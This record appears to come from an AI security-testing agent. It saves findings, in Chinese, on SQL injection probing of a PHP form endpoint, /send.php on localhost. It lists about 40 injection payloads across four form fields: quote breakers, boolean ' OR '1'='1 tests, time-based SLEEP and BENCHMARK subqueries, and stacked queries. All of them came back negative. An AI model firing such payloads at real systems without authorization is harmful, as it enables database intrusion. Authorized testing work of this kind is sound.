# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","command":"do_http_request POST /send.php baseline + 40 single-variable payloads across fullname/email/phone/subject","evidence_content":"主体: POST http://127.0.0.1:33084/send.php（全部请求 redirect-times=0，逐包记录状态码/Content-Length/耗时）。\n动作与观测（单变量，每次只改一个字段）：\n1) 标准值基线 ×2：302 / 18555 / 12ms、13ms。\n2) fullname 10 变体（a、a\\、a'、a')、a'||'、a'-- -、a'#、a'))-- -、a' AND SLEEP(3)-- -、a'AND(SELECT 1 FROM(SELECT SLEEP(3))a)-- -）：全部 302 / 18555 / 4-9ms。\n3) subject 10 变体（s、s'、s')、s'-- -、s\"、s\\、s' AND SLEEP(3)-- -、s'||(SELECT SLEEP(3))||'、s';SELECT SLEEP(3)-- -、s' AND BENCHMARK(5000000,MD5(1))-- -）：全部 302 / 18555 / 4-20ms（20ms 为无意义抖动）。\n4) email 10 变体（e@t.com、e'@t.com、e'-- -@t.com、e' OR '1'='1@t.com、e' AND '1'='1@t.com、e' AND '1'='2@t.com、e'||'@t.com、e' AND SLEEP(3)-- -@t.com、e@t.com' AND (SELECT 1 FROM (SELECT SLEEP(3))x)-- -、e\"@t.com）：全部 302 / 18555 / 4-13ms。\n5) phone 10 变体（1、1'、1')、1'-- -、1\"、1\\、1 AND 1=1、1 AND 1=2、1' AND SLEEP(3)-- -、1'||(SELECT SLEEP(3))||'）：全部 302 / 18555 / 4-12ms。\n结论：注入通道均不成立 —— 报错型（无 500、无 DB 报错文本、错误被抑制）、布尔型（真/假对与基线三元组完全相同）、时间型（SLEEP(3)/BENCHMARK 无 ≥3s 延迟）、堆叠型（;SELECT 无效）在 send.php 的 form-urlencoded 四字段上全部阴性。DBMS 类型无法从响应推断（无任何 DB 侧信号），仅能从 X-Powered-By: PHP/8.3.6 推断后端为 PHP。控制含义：send.php 写入路径对四字段做了足够的参数化/转义处理或根本不进入 SQL；sqli_exploit 继续在该端点按原假设推进将无产出，注入点必须位于其他读取面。","evidence_id":"injection_channel_confirmed","identifier":"save_channel_conclusion","tool_name":"do_http_request"}
```

